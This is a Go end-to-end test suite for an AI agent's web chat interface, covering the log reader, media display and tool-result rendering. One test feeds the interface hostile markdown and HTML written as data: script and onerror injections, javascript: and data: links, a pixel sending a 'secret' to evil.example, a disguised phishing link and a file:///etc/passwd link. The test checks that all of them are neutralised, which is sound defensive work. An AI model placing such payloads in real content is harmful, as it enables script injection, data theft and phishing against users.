package web

import (
	"bytes"
	"encoding/json"
	"fmt"
	"image"
	"image/color"
	"image/png"
	"path/filepath"
	"strconv"
	"strings"
	"testing"
	"time"

	"google.golang.org/protobuf/types/known/structpb"
	"google.golang.org/protobuf/types/known/timestamppb"

	agentv1 "github.com/lotekrelay/icebath-server/v2/pkg/gen/icebath/plugins/agent/v1"
	sessionsv1 "github.com/lotekrelay/icebath-server/v2/pkg/gen/icebath/sessions/v1"
	toolsv1 "github.com/lotekrelay/icebath-server/v2/pkg/gen/icebath/tools/v1"
)

// TestChatLogReader reads the output of a command of 20,000 lines from its first to its last line, looks for something in it, and copies it.
func TestChatLogReader(t *testing.T) {
	m := newModel(t)
	m.On("Count", say{Tool: "terminal", Args: map[string]any{"command": `for i in $(seq 1 20000); do echo "line $i of the long output"; done`}}, say{Text: "Counted."})
	r := talk(t, m, options{Prepare: logFree})
	r.Say("Count")
	session := r.Session()
	r.See("Counted.")
	r.Idle(session)
	r.Press("Alt+J", "Enter")
	r.Reach("Read all")
	r.Press("Enter")
	r.Until("the reader with the focus on the lines", `document.activeElement.matches('.reader .l-lines')`)
	r.Within(time.Minute, "every line", `document.querySelector('.reader-head').innerText.includes('20,000 lines')`)
	r.See("line 1 of the long output")
	r.Shot("reader")
	r.Press("End")
	r.Until("the last line", `(() => { const b = document.querySelector('.reader .l-lines').getBoundingClientRect(), all = [...document.querySelectorAll('.reader .l-ln')].at(-1); return all.innerText === 'line 20000 of the long output' && all.getBoundingClientRect().bottom <= b.bottom + 9 })()`)
	r.Shot("reader-end")
	r.Press("/")
	r.Type("line 12345 of")
	r.Until("the line that was looked for", `document.querySelector('.reader .l-ln.now mark')?.innerText === 'line 12345 of' && document.querySelector('.found-n').innerText === '1 of 1 line'`)
	r.Shot("reader-search")
	r.Eval(`document.querySelector('.reader .l-lines').focus(); navigator.clipboard.writeText = (t) => { window.copied = t; return Promise.resolve() }`, nil)
	r.Press("c")
	r.Until("all of it copied", `(() => { const all = (window.copied ?? '').trim().split('\n'); return all.length === 20000 && all[0] === 'line 1 of the long output' && all.at(-1) === 'line 20000 of the long output' })()`)
	// The focus goes back to where the reader was opened.
	r.Press("Escape")
	r.Until("the focus back in the transcript", `!document.querySelector('.reader') && document.activeElement.innerText.startsWith('Read all')`)
}

// TestChatLogReaderExpired opens the output of a command after its file went, and an output the server no longer knows.
func TestChatLogReaderExpired(t *testing.T) {
	m := newModel(t)
	m.On("Count", say{Tool: "terminal", Args: map[string]any{"command": `for i in $(seq 1 20000); do echo "line $i of the long output"; done`}}, say{Text: "Counted."})
	r := talk(t, m, options{Prepare: logFree})
	r.Allow("404", "400", "403", "412")
	r.Say("Count")
	session := r.Session()
	r.See("Counted.")
	r.Idle(session)
	var path string
	for _, stored := range r.Stored(session) {
		for _, f := range stored.GetResult().GetSaved() {
			path = f.GetPath()
		}
	}
	if path == "" {
		t.Fatal("The server saved no output.")
	}
	if !strings.HasPrefix(path, filepath.Dir(r.Dir)) {
		t.Fatalf("The output is at %s, outside the folder of the test.", path)
	}
	logRemove(t, path)
	r.Press("Alt+J", "Enter")
	r.Reach("Read all")
	r.Press("Enter")
	r.Until("the server's words", `document.querySelector('.reader .outcome.bad')?.innerText.length > 20`)
	var said string
	r.Eval(`document.querySelector('.reader .outcome.bad').innerText`, &said)
	t.Logf("A file that went: %s", said)
	r.Shot("reader-expired")
	// What the agent got is still there.
	r.See("This is what the agent got of it.")
	r.Until("its lines", `document.querySelector('.reader .l-lines').textContent.includes('line 1 of the long output')`)
	r.ReachBack("The whole output")
	r.Press("ArrowLeft", "Enter")
	r.Until("what the agent got alone", `!document.querySelector('.reader .outcome.bad') && document.querySelector('.reader [aria-checked=true]').innerText === 'What the agent got'`)
	r.Visit("chat/" + session + "?panel=reader&about=999999")
	r.See("This message is no longer part of the conversation")
	r.Shot("reader-gone")
}

// TestChatLogHostile shows a reply that tries to load, to run and to lead somewhere it should not.
func TestChatLogHostile(t *testing.T) {
	m := newModel(t)
	m.On("Be hostile", say{Text: strings.Join([]string{
		"![pixel](https://evil.example/pixel.png?secret=1)", "<img src=x onerror=\"window.owned=1\"><script>window.owned=1</script>", "[click me](javascript:window.owned=1) and [data](data:text/html,<script>window.owned=1</script>)",
		"[https://bank.example/login](https://evil.example/login)", "<svg onload=window.owned=1>", "[ok](https://good.example/page) and [mail](mailto:a@good.example)", "<a href=\"https://evil.example\" style=\"position:fixed;inset:0\">cover</a>",
		"[up](/webapp/settings) and [file](file:///etc/passwd)", strings.Repeat("[", 3000) + "deep" + strings.Repeat("](", 50), strings.Repeat("> ", 400) + "far in", strings.Repeat("*_", 2000) + "marks", "The end of it."}, "\n\n")})
	r := talk(t, m, options{})
	r.Say("Be hostile")
	session := r.Session()
	r.Idle(session)
	r.Within(30*time.Second, "the whole reply", `document.body.innerText.includes('The end of it.')`)
	var bad []string
	r.Eval(`(() => { const box = `+logLast+`, out = []
		if (window.owned) out.push('a script ran')
		for (const e of box.querySelectorAll('img,script,iframe,object,embed,link,style,form,svg:not([aria-hidden])')) out.push(e.outerHTML.slice(0, 80))
		for (const e of box.querySelectorAll('.md *')) for (const a of e.attributes) if (/^on|^style$|^src$/.test(a.name)) out.push(e.outerHTML.slice(0, 80))
		for (const a of box.querySelectorAll('.md a')) if (!/^(https?:|mailto:)/.test(a.dataset.to) || a.hasAttribute('href')) out.push(a.outerHTML)
		if (performance.getEntriesByType('resource').some(e => !e.name.startsWith(location.origin))) out.push('it loaded something')
		return out })()`, &bad)
	if len(bad) > 0 {
		t.Errorf("The hostile reply got through:\n%s", strings.Join(bad, "\n"))
	}
	r.See("Image: pixel")
	r.See("(evil.example)")
	// A link opens through the shell in a tab of its own.
	r.Eval(`window.open = (...a) => { window.opened = a }`, nil)
	r.Eval(`[...`+logLast+`.querySelectorAll('a')].find(a => a.innerText === 'ok').focus()`, nil)
	r.Press("Enter")
	r.Until("the link", `window.opened?.[0] === 'https://good.example/page' && window.opened[2] === 'noopener,noreferrer'`)
	r.Until("the page to stay", `location.pathname.startsWith('/webapp/chat/')`)
	r.Shot("hostile")
}

type logSample struct {
	title, preview string
	icon           toolsv1.ToolIcon
	kind           toolsv1.ToolViewKind
	raw            string
	failed         bool
	message        *sessionsv1.Message
	want           []string
}

func logPicture(t *testing.T) []byte {
	img := image.NewRGBA(image.Rect(0, 0, 320, 160))
	for x := range 320 {
		for y := range 160 {
			img.Set(x, y, color.RGBA{uint8(x / 2), uint8(y), 200, 255})
		}
	}
	var out bytes.Buffer
	if err := png.Encode(&out, img); err != nil {
		t.Fatal(err)
	}
	return out.Bytes()
}

// TestChatLogKinds draws a result of every kind from its typed fields, and every other kind of entry. None shows as JSON.
func TestChatLogKinds(t *testing.T) {
	samples := []logSample{
		{title: "Shell", preview: "make test", icon: toolsv1.ToolIcon_TOOL_ICON_SHELL, kind: toolsv1.ToolViewKind_TOOL_VIEW_KIND_TERMINAL, raw: `{"output":"compile\nlink\u001b[32m ok\u001b[0m\n10%\r100%","stderr":"warning: old flag","exit_code":0,"error":null,"approval":"Command was approved by the user."}`, want: []string{"link ok", "100%", "warning: old flag", "approved by the user"}},
		{title: "Shell", preview: "grep nothing", icon: toolsv1.ToolIcon_TOOL_ICON_SHELL, kind: toolsv1.ToolViewKind_TOOL_VIEW_KIND_TERMINAL, raw: `{"output":"","exit_code":1,"error":null,"exit_code_meaning":"No matches found (not an error)"}`, want: []string{"exit 1", "No matches found"}},
		{title: "Edit", preview: "a.go", icon: toolsv1.ToolIcon_TOOL_ICON_EDIT, kind: toolsv1.ToolViewKind_TOOL_VIEW_KIND_DIFF, raw: `{"success":true}`, want: []string{"+1", "−1", "var x = 2", "var x = 1", "func main()"}, message: &sessionsv1.Message{Result: &toolsv1.ToolResult{Diff: []*toolsv1.DiffLine{
			{Kind: toolsv1.DiffLineKind_DIFF_LINE_KIND_HEADER, Text: "+++ b/a.go"}, {Kind: toolsv1.DiffLineKind_DIFF_LINE_KIND_HUNK, Text: "@@ -41,2 +41,2 @@ func main()"}, {Kind: toolsv1.DiffLineKind_DIFF_LINE_KIND_CONTEXT, Text: " package a"}, {Kind: toolsv1.DiffLineKind_DIFF_LINE_KIND_REMOVED, Text: "-var x = 1"}, {Kind: toolsv1.DiffLineKind_DIFF_LINE_KIND_ADDED, Text: "+var x = 2"}}}}},
		{title: "Web search", preview: "tides", icon: toolsv1.ToolIcon_TOOL_ICON_SEARCH, kind: toolsv1.ToolViewKind_TOOL_VIEW_KIND_SEARCH_RESULTS, raw: `{"results":[{"title":"Tides explained","url":"https://example.com/tides","description":"Why the sea rises twice a day."},{"title":"Moon","url":"https://example.com/moon","description":"It pulls."}]}`, want: []string{"2 matches", "Tides explained", "https://example.com/tides", "Why the sea rises"}},
		{title: "Connections", icon: toolsv1.ToolIcon_TOOL_ICON_SERVER, kind: toolsv1.ToolViewKind_TOOL_VIEW_KIND_CONNECTIONS, raw: `{"status":"ok","servers":[{"name":"github","state":"connected","shown":"Connected","tools":12},{"name":"notion","state":"failed","shown":"Failed","error":"The sign-in expired."}]}`, want: []string{"2 connections", "github", "12 tools", "The sign-in expired."}},
		{title: "Ask", icon: toolsv1.ToolIcon_TOOL_ICON_ASK, kind: toolsv1.ToolViewKind_TOOL_VIEW_KIND_CLARIFY, raw: `{"responses":[{"question":"Which branch?","status":"answered","user_response":"dev"},{"question":"Push it?","status":"skipped","user_response":null}]}`, want: []string{"Which branch?", "dev", "Push it?", "skipped"}},
		{title: "Tasks", icon: toolsv1.ToolIcon_TOOL_ICON_PLAN, kind: toolsv1.ToolViewKind_TOOL_VIEW_KIND_TASK_LIST, raw: `{"todos":[{"id":"a","content":"Outer","status":"in_progress"},{"id":"b","content":"Inner","status":"completed","parent":"a"},{"id":"c","content":"Later","status":"pending"},{"id":"d","content":"Dropped","status":"cancelled"}],"revision":3}`, want: []string{"2 of 4 done", "Outer", "Inner", "Later"}},
		{title: "Read web page", icon: toolsv1.ToolIcon_TOOL_ICON_FETCH, kind: toolsv1.ToolViewKind_TOOL_VIEW_KIND_FILE_READ, raw: `{"results":[{"url":"https://example.com","title":"Example","content":"# Welcome\n\nHello there.","error":null},{"url":"https://nope.example","title":"","content":"","error":"The page did not answer."}]}`, want: []string{"2 pages", "Example", "The page did not answer."}},
		{title: "Weather", raw: `{"city":"Bergen","wind_speed":12.5,"rain":true,"hours":[{"name":"Noon","degrees":8},{"name":"Night","degrees":3}],"detail":"{\"gusts\":[1,2]}"}`, want: []string{"City", "Bergen", "Wind speed", "12.5", "yes", "Noon", "Degrees", "Gusts"}},
		{title: "Read", preview: "main.go", icon: toolsv1.ToolIcon_TOOL_ICON_READ, kind: toolsv1.ToolViewKind_TOOL_VIEW_KIND_FILE_READ, raw: `{"content":"41|func main() {\n42|\trun(\"it\") // now\n43|}","total_lines":90}`, want: []string{"3 of 90 lines", "func main()"}},
		{title: "Strange", raw: "Plain words from a tool nobody knows.", want: []string{"Plain words from a tool"}},
		{title: "Strange", raw: `{"error":"It broke in half."}`, failed: true, want: []string{"It broke in half."}},
		{title: "Github: List issues", icon: toolsv1.ToolIcon_TOOL_ICON_SERVER, kind: toolsv1.ToolViewKind_TOOL_VIEW_KIND_CONTENT_BLOCKS, raw: "Two issues.", want: []string{"Two issues.", "the readme", "How it works", "reads like instructions", "marked as data", "from outside"}, message: &sessionsv1.Message{
			Injections: []*sessionsv1.Injection{{From: "Github", Threats: []string{"prompt_injection"}, Did: "fenced"}},
			Result:     &toolsv1.ToolResult{Outside: true, Blocks: []*toolsv1.ContentBlock{{Type: "text", Text: "**Two** issues."}, {Type: "image", Data: logPicture(t), MimeType: "image/png", Name: "A chart"}, {Type: "resource_link", Uri: "https://example.com/readme", Name: "the readme", Description: "How it works"}}}}},
		{title: "Delegate", icon: toolsv1.ToolIcon_TOOL_ICON_AGENT, kind: toolsv1.ToolViewKind_TOOL_VIEW_KIND_DELEGATION, raw: "{}", want: []string{"2 tasks", "Found eight.", "It ran out of time.", "timeout"}, message: &sessionsv1.Message{Result: &toolsv1.ToolResult{Delegation: &toolsv1.Delegation{TotalSeconds: 12, Tasks: []*toolsv1.DelegatedTask{
			{Status: "completed", Summary: "Found eight.", Seconds: 4, Model: "model-a"}, {Index: 1, Status: "timeout", Error: "It ran out of time.", Seconds: 12}}}}}},
		{title: "Generate image", preview: "a boat", icon: toolsv1.ToolIcon_TOOL_ICON_WRITE, kind: toolsv1.ToolViewKind_TOOL_VIEW_KIND_MEDIA_IMAGE, raw: `{"success":true,"width":320,"height":160}`, want: []string{"320 × 160"}, message: &sessionsv1.Message{Media: []*sessionsv1.Media{{MimeType: "image/png", Data: logPicture(t)}}}},
		{title: "Read again", preview: "main.go", icon: toolsv1.ToolIcon_TOOL_ICON_READ, kind: toolsv1.ToolViewKind_TOOL_VIEW_KIND_FILE_READ, raw: "(same)", want: []string{"same as before", "Go to that one"}, message: &sessionsv1.Message{Result: &toolsv1.ToolResult{Repeats: "k0"}}},
	}
	for _, as := range []struct {
		name string
		options
	}{{"dark", options{}}, {"light", options{Light: true}}, {"phone", options{Phone: true}}} {
		t.Run(as.name, func(t *testing.T) {
			r := talk(t, newModel(t), as.options)
			r.Say("Hello")
			session := r.Session()
			r.Idle(session)
			r.See("Understood.")
			at := time.Now()
			id := int64(1000)
			next := func(m *sessionsv1.Message) *agentv1.WatchResponse {
				id++
				m.Id, m.Uid, m.Time = id, "u"+strconv.FormatInt(id, 10), timestamppb.New(at.Add(time.Duration(id-1000)*time.Second))
				return logMessage(m)
			}
			paste := strings.TrimSuffix(strings.Repeat("a pasted line\n", 40), "\n")
			label := fmt.Sprintf("[[ [40 lines · %d characters] ]]", len(paste))
			events := []*agentv1.WatchResponse{next(&sessionsv1.Message{Role: sessionsv1.Role_ROLE_USER, Text: "Try them all with " + paste + " in it", Shown: "Try them all with " + label + " in it",
				Attachments: []*sessionsv1.Attachment{{Reference: "@file:notes/plan.md", Tokens: 1200}, {Reference: "@file:gone.md", Failure: "There is no such file."}}, Reactions: []*sessionsv1.Reaction{{Emoji: "👀", Author: "agent"}}, Media: []*sessionsv1.Media{{MimeType: "image/png", Data: logPicture(t)}}})}
			for i, s := range samples {
				made := &sessionsv1.Message{}
				if s.message != nil {
					made = &sessionsv1.Message{Injections: s.message.GetInjections(), Media: s.message.GetMedia(), Result: s.message.GetResult()}
				}
				made.Role, made.ToolCallId, made.Text, made.Failed = sessionsv1.Role_ROLE_TOOL, "k"+strconv.Itoa(i), s.raw, s.failed
				if made.Result == nil {
					made.Result = &toolsv1.ToolResult{}
				}
				made.Result.Kind = s.kind
				if strings.HasPrefix(s.raw, "{") {
					var v any
					if err := json.Unmarshal([]byte(s.raw), &v); err != nil {
						t.Fatal(err)
					}
					made.Result.Data, _ = structpb.NewValue(v)
					if s.failed {
						made.Result.Error = v.(map[string]any)["error"].(string)
					}
				}
				events = append(events, next(&sessionsv1.Message{Role: sessionsv1.Role_ROLE_ASSISTANT, Commentary: map[bool][]string{true: {"Now to something else."}}[i == 3], ToolCalls: []*sessionsv1.ToolCall{{Id: "k" + strconv.Itoa(i), Name: "x", Labels: []*sessionsv1.ToolLabel{{App: s.title, Text: s.title, Preview: s.preview, Icon: s.icon, ViewKind: s.kind}}}}}), next(made))
			}
			card := `{"extension":"weather","title":"Forecast for Bergen","text":"Rain until **noon**.","attrs":{"wind":"12 m/s"}}`
			events = append(events,
				next(&sessionsv1.Message{Role: sessionsv1.Role_ROLE_USER, Display: "steer", Text: "Look at the gateway too."}),
				next(&sessionsv1.Message{Role: sessionsv1.Role_ROLE_ASSISTANT, Text: "That was all of them.", Reasoning: "Nothing is left to show.", Media: []*sessionsv1.Media{{MimeType: "image/png", Data: logPicture(t)}}}),
				next(&sessionsv1.Message{Role: sessionsv1.Role_ROLE_USER, Display: "extension_card", Text: "Rain until noon.", Shown: card}),
				&agentv1.WatchResponse{Event: &agentv1.WatchResponse_ExtensionEvent{ExtensionEvent: &agentv1.ExtensionEvent{Extension: "weather", Name: "weather.message", Event: "message", Payload: &structpb.Struct{Fields: map[string]*structpb.Value{"id": structpb.NewStringValue("p1"), "text": structpb.NewStringValue("The wind turns **north**.")}}}}},
				next(&sessionsv1.Message{Role: sessionsv1.Role_ROLE_USER, Summary: true, CompactedMessages: 12, Text: "Everything before this was about boats."}),
				next(&sessionsv1.Message{Role: sessionsv1.Role_ROLE_USER, Once: "delegation:7:done", Text: "The subagent found eight callers."}),
				next(&sessionsv1.Message{Role: sessionsv1.Role_ROLE_ASSISTANT, Text: "Eight callers, then."}),
				next(&sessionsv1.Message{Role: sessionsv1.Role_ROLE_USER, Text: "A secret", Withheld: "It named a password."}),
				next(&sessionsv1.Message{Role: sessionsv1.Role_ROLE_USER, Text: "Something else", Refused: "The provider refused to answer this."}))
			for _, n := range []*agentv1.Notice{{Kind: agentv1.NoticeKind_NOTICE_KIND_ANSWERED, Command: "/status", Text: "/status\n**Session**\n- `model-a` answers"}, {Kind: agentv1.NoticeKind_NOTICE_KIND_WARNING, Text: "A fallback model took over."}, {Kind: agentv1.NoticeKind_NOTICE_KIND_REFUSED, Command: "/nope", Text: "/nope is no command."},
				{Kind: agentv1.NoticeKind_NOTICE_KIND_FAILED, Text: "The reply failed because the provider did not answer."}, {Kind: agentv1.NoticeKind_NOTICE_KIND_STEERED, Text: "The agent reads this at its next step.", Steered: "and check the ping timer"}, {Kind: agentv1.NoticeKind_NOTICE_KIND_QUEUED, Text: "This is sent when the reply ends."}} {
				events = append(events, &agentv1.WatchResponse{Event: &agentv1.WatchResponse_Noted{Noted: n}})
			}
			events = append(events, &agentv1.WatchResponse{Event: &agentv1.WatchResponse_Stopped{Stopped: &agentv1.TurnStopped{Cause: agentv1.StopCause_STOP_CAUSE_STALLED, Notice: "The reply made no progress, so it was stopped."}}},
				&agentv1.WatchResponse{Event: &agentv1.WatchResponse_Side{Side: &agentv1.SideResult{TaskId: "s1", Kind: "btw", Question: "What is a tide?", Text: "The sea **rising**."}}},
				&agentv1.WatchResponse{Event: &agentv1.WatchResponse_Side{Side: &agentv1.SideResult{TaskId: "s2", Kind: "background", Question: "Count the boats", Text: "There are 14.", SessionId: session}}})
			logSend(r, session, events...)
			r.See("There are 14.")
			// The work of the turn unfolds, and every kind says what it holds.
			r.Eval(`document.querySelectorAll('.tn')[1].querySelector('.l-fold').click()`, nil)
			r.Until("the work", `document.querySelectorAll('.tn')[1].querySelectorAll('.tool').length > 10`)
			r.Eval(`document.querySelectorAll('.tn')[1].querySelectorAll('.run-of > header .opens').forEach(b => b.click())`, nil)
			r.Eval(`new Promise(done => setTimeout(() => { document.querySelectorAll('.tn')[1].querySelectorAll('.tool .opens[aria-expanded=false]').forEach(b => b.click()); done() }, 100))`, nil)
			for _, s := range samples {
				for _, want := range s.want {
					r.See(want)
				}
			}
			for _, want := range []string{"Now to something else.", "Look at the gateway too.", "That was all of them.", "Reasoned", "Forecast for Bergen", "12 m/s", "The wind turns north.", "12 older messages summarized", "A subagent reported", "A hook kept this from the model.", "It named a password.", "The provider refused to answer this.",
				"There is no such file.", "@file:notes/plan.md", "1.2K tokens", "the agent", "A fallback model took over.", "/nope is no command.", "did not answer.", "and check the ping timer", "This is sent when the reply ends.", "The reply made no progress", "What is a tide?", "Done in the background"} {
				r.See(want)
			}
			var text string
			r.Eval(logTalk+`.innerText`, &text)
			for _, never := range []string{`{"`, `":`, "41|", "(same)", "**", "[["} {
				if strings.Contains(text, never) {
					t.Errorf("The transcript shows %q: %s", never, text[max(0, strings.Index(text, never)-80):min(len(text), strings.Index(text, never)+80)])
				}
			}
			r.Until("the pictures", `[...document.querySelectorAll('.medium img')].length >= 4 && [...document.querySelectorAll('.medium img')].every(i => i.naturalWidth === 320)`)
			// A paste is behind its label.
			r.Eval(`document.querySelector('.l-paste').click()`, nil)
			r.Until("the paste", `document.querySelector('.said pre.l-words')?.innerText.split('\n').length === 40`)
			r.Eval(`document.querySelector('.l-paste').click()`, nil)
			r.Until("the paste to fold", `!document.querySelector('.said pre.l-words')`)
			// A repeat leads to the result it repeats.
			r.Eval(`[...document.querySelectorAll('.l-left button')].find(b => b.innerText === 'Go to that one').click()`, nil)
			r.Until("the earlier result", `document.querySelector('.tool.l-found')?.dataset.call === 'k0'`)
			var wrong []string
			r.Eval(faults, &wrong)
			if len(wrong) > 0 {
				t.Errorf("What is wrong with how it is drawn:\n  %s", strings.Join(wrong, "\n  "))
			}
			var height, view float64
			r.Eval(logTalk+`.scrollHeight`, &height)
			r.Eval(logTalk+`.clientHeight`, &view)
			for i := 0; float64(i)*(view-40) < height; i++ {
				r.Eval(fmt.Sprintf("%s.scrollTop = %v", logTalk, float64(i)*(view-40)), nil)
				r.Shot(fmt.Sprintf("kinds-%s-%02d", as.name, i))
			}
		})
	}
}

// TestChatLogMedia shows an image that a result only names, read from the folder the commands run in, large and saved, and a file that is none.
func TestChatLogMedia(t *testing.T) {
	r := talk(t, newModel(t), options{Prepare: func(r *rig) {
		logFile(r, "boat.png", string(logPicture(t)))
		logFile(r, "storm.mp4", "no video at all")
	}})
	r.Say("Hello")
	session := r.Session()
	r.Idle(session)
	r.See("Understood.")
	result := func(id int64, kind toolsv1.ToolViewKind, field, path string) *agentv1.WatchResponse {
		data, err := structpb.NewValue(map[string]any{"success": true, field: path})
		if err != nil {
			t.Fatal(err)
		}
		return logMessage(&sessionsv1.Message{Role: sessionsv1.Role_ROLE_TOOL, Id: id, Uid: "r" + path, ToolCallId: path, Result: &toolsv1.ToolResult{Kind: kind, Data: data}})
	}
	call := func(id int64, title string, kind toolsv1.ToolViewKind, path string) *agentv1.WatchResponse {
		return logMessage(&sessionsv1.Message{Role: sessionsv1.Role_ROLE_ASSISTANT, Id: id, Uid: "c" + path, ToolCalls: []*sessionsv1.ToolCall{{Id: path, Name: "x", Labels: []*sessionsv1.ToolLabel{{App: title, Text: title, ViewKind: kind}}}}})
	}
	boat, storm, none := filepath.Join(logFolder(r), "boat.png"), filepath.Join(logFolder(r), "storm.mp4"), filepath.Join(logFolder(r), "none.png")
	r.Allow("404", "500", "400")
	pictures, films := toolsv1.ToolViewKind_TOOL_VIEW_KIND_MEDIA_IMAGE, toolsv1.ToolViewKind_TOOL_VIEW_KIND_MEDIA_VIDEO
	logSend(r, session, &agentv1.WatchResponse{Event: &agentv1.WatchResponse_Busy{Busy: true}},
		call(2001, "Draw a boat", pictures, boat), result(2002, pictures, "image", boat), call(2003, "Film a storm", films, storm), result(2004, films, "video", storm), call(2005, "Draw nothing", pictures, none), result(2006, pictures, "image", none))
	r.Until("the image", `document.querySelector('.medium img')?.naturalWidth === 320`)
	r.Until("why there is no other one", `[...document.querySelectorAll('.medium .outcome.bad')].some(e => e.innerText.length > 10)`)
	r.Eval(`document.querySelector('.medium .shot').focus()`, nil)
	r.Press("Enter")
	r.Until("the image large", `document.querySelector('.lightbox img')?.naturalWidth === 320`)
	r.Shot("media-large")
	r.Press("Escape")
	r.Until("the focus back on it", `!document.querySelector('.lightbox') && document.activeElement.matches('.shot')`)
	r.Eval(`[...document.querySelectorAll('.medium button')].find(b => b.innerText === 'Load and play it').focus()`, nil)
	r.Press("Enter")
	r.See("This browser cannot show storm.mp4.")
	r.Shot("media")
}

// TestChatLogFailureOnce fails a reply. The card with the remedies tells it alone, and once the next reply runs the notice stands in its place.
func TestChatLogFailureOnce(t *testing.T) {
	m := newModel(t)
	m.On("Fail now", say{Fail: 400})
	r := talk(t, m, options{})
	r.Say("Fail now")
	session := r.Session()
	r.Within(time.Minute, "the card of the failure", `document.querySelector('.l-tail').innerText.includes('refused the format')`)
	r.Idle(session)
	r.Until("no notice beside it", `!document.querySelector('.told-you.failed')`)
	r.Shot("failure")
	r.Say("Go on then")
	r.Until("the notice as history", `document.querySelector('.told-you.failed')?.innerText.includes('The scripted model failed') && document.querySelectorAll('.told-you.failed').length === 1`)
	r.Until("no card", `!document.querySelector('.l-tail').innerText.includes('refused the format')`)
	r.Shot("failure-later")
}
